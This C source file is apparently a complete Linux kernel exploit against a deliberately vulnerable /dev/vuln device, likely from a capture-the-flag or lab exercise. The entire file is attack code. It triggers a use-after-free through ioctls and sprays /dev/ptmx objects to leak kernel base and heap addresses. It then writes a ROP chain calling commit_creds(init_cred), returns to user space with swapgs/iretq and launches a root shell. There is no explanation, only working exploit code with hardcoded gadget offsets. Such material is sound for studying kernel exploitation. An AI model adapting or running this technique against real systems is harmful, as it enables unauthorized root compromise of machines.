#define _GNU_SOURCE
#include <assert.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <stdint.h>
#include <pthread.h>
#include <syscall.h>
#include <sys/msg.h>
#include <sys/shm.h>
#include <sys/types.h>
#include <sys/xattr.h>
#include <signal.h>

typedef uint8_t u8;
typedef uint16_t u16;
typedef uint32_t u32;
typedef uint64_t u64;

typedef int8_t i8;
typedef int16_t i16;
typedef int32_t i32;
typedef int64_t i64;

#define DEBUG
#ifdef DEBUG
#define errExit(msg)        \
    do                      \
    {                       \
        perror(msg);        \
        exit(EXIT_FAILURE); \
    } while (0)
#define WAIT()                \
    do                        \
    {                         \
        puts("[WAITING...]"); \
        getchar();            \
    } while (0)

#define logOK(msg, ...) dprintf(2, "[+] " msg "\n", ##__VA_ARGS__);
#define logInfo(msg, ...) dprintf(2, "[*] " msg "\n", ##__VA_ARGS__);
#define logErr(msg, ...) dprintf(2, "[!] " msg "\n", ##__VA_ARGS__);
#else
#define errExit(...) \
    do               \
    {                \
    } while (0)

#define WAIT(...) errExit(...)
#define logOK(...) errExit(...)
#define logInfo(...) errExit(...)
#define logErr(...) errExit(...)
#endif

#define dev "/dev/vuln"
#define obj "/dev/ptmx"

#define ALLOC 0x4008B900
#define FREE 0xB901
#define USE_READ 0x8001B902
#define USE_WRITE 0x4001B902

u64 user_ip;
u64 user_cs;
u64 user_rflags;
u64 user_sp;
u64 user_ss;

void get_shell()
{
    if (getuid())
    {
        errExit("NO ROOT");
    }
    logOK("Rooted!");
    char *argv[] = {"/bin/sh", NULL};
    char *envp[] = {NULL};
    execve(argv[0], argv, envp);
}

void save_state()
{
    __asm__(
        ".intel_syntax noprefix;"
        "mov user_cs, cs;"
        "mov user_ss, ss;"
        "mov user_sp, rsp;"
        "pushf;"
        "pop user_rflags;"
        ".att_syntax;"
        );
    user_ip = (u64)get_shell + 5;
    logInfo("Saved user state");
}

void shellcode()
{
    __asm__(
        ".intel_syntax noprefix;"
        "swapgs;"
        "mov r15, user_ss;"
        "push r15;"
        "mov r15, user_sp;"
        "push r15;"
        "mov r15, user_rflags;"
        "push r15;"
        "mov r15, user_cs;"
        "push r15;"
        "mov r15, user_ip;"
        "push r15;"
        "iretq;"
        ".att_syntax;"
        );
}

void pin_cpu(int cpu_num)
{
    cpu_set_t cpu_set;
    CPU_ZERO(&cpu_set);
    CPU_SET(cpu_num, &cpu_set);
    if (sched_setaffinity(syscall(SYS_gettid), sizeof(cpu_set_t), &cpu_set) != 0)
        errExit("sched_setaffinity failed");
    logOK("Process pinned to CPU %d", cpu_num);
    return;
}

int globalfd = 0;
int junk[0x100];
u64 kbase = 0, kheap = 0;
u64 add_rsp_0x28 = 0x473824;
u64 leave_ret = 0x324e3;
u64 pop_rdi_ret = 0x2ccdcd;
u64 init_cred = 0x1a52fc0;
u64 commit_creds = 0xb9970;
u64 return_to_usermode = 0x1001670;
u64 * buffer;

void alloc_dev(i64 size)
{
    if (ioctl(globalfd, ALLOC, &size) < 0)
    {
        logErr("Failed to allocate %d bytes on device %s", size, dev);
        return;
    }
    else
        logInfo("Allocated %d bytes on device %s", size, dev);
    return;
}

void free_dev()
{
    if (ioctl(globalfd, FREE) < 0)
    {
        logErr("Failed to free device %s", dev);
        return;
    }
    else
        logInfo("Freed device %s", dev);
    return;
}

void read_dev(int size, char * buf)
{
    if (ioctl(globalfd, USE_READ, buf) < 0)
    {
        logErr("Failed to read from device %s", dev);
        return;
    }
    else
        logInfo("Read %d bytes from device %s", size, dev);
    return;
}

void write_dev(int size, char * buf)
{
    if (ioctl(globalfd, USE_WRITE, buf) < 0)
    {
        logErr("Failed to write to device %s", dev);
        return;
    }
    else
        logInfo("Wrote %d bytes to device %s", size, dev);
    return;
}

void spray()
{
    for(int i = 0; i < 0x100; i++)
    {
        junk[i] = open(obj, O_RDWR);
        if(junk[i] < 0)
        {
            logErr("Failed to open %s[%d]", obj, i);
            return;
        }
    }
}

void trigger_read()
{
    for(int i = 0; i < 0x100; i++)
    {
        if (ioctl(junk[i], 0xdeadbeefdeaddead, 0xdeadbeefdeadc0de) < 0)
        {
            logErr("Failed to read from %s[%d]", obj, i);
            return;
        }
    }
}

int main(int argc, char **argv, char **envp)
{
    signal(SIGSEGV, get_shell);
    pin_cpu(0);
    buffer = malloc(0x1000);
    save_state();
    globalfd = open(dev, O_RDWR);
    if (globalfd < 0)
    {
        logErr("Failed to open device %s", dev);
        return -1;
    }
    logInfo("Opened device %s with fd %d", dev, globalfd);
    alloc_dev(0x2e0);
    free_dev();
    spray();
    read_dev(0x2e0, (char *)buffer);
    for(int i = 0; i < (0x2e0 >> 3); i++)
        printf("buffer[%d] = 0x%lx\n", i, buffer[i]);
    
    kbase = buffer[4] - 0x1285100;
    add_rsp_0x28 += kbase;
    leave_ret += kbase;
    pop_rdi_ret += kbase;
    init_cred += kbase;
    commit_creds += kbase;
    return_to_usermode += kbase;
    kheap = buffer[8] - 0x40;
    logInfo("Kernel base address: 0x%lx", kbase);
    logInfo("Kernel heap address: 0x%lx", kheap);
    getchar();
    
    for (int i = 1; i <= (0x2e0 >> 3); i++)
        buffer[i] = 0xdead0000 + (i << 8);
    buffer[1] = add_rsp_0x28;
    buffer[2] = kheap - 0x38;
    buffer[4] = kheap - 0x38;
    buffer[5] = leave_ret;
    // Rop at buffer[7]
    buffer[7] = pop_rdi_ret;
    buffer[8] = init_cred;
    buffer[9] = commit_creds;   
    buffer[10] = return_to_usermode + 49;
    buffer[0xd] = user_ip;
    buffer[0xe] = user_cs;
    buffer[0xf] = user_rflags;
    buffer[0x10] = user_sp;
    buffer[0x11] = user_ss;

    for (int i = 0; i <= (0x2e0 >> 3); i++)
        printf("buffer[%d] = 0x%lx\n", i, buffer[i]);
        
    write_dev(0x2e0, (char *)buffer);
    logInfo("Gadget at: 0x%lx", leave_ret);
    getchar();
    trigger_read();
}
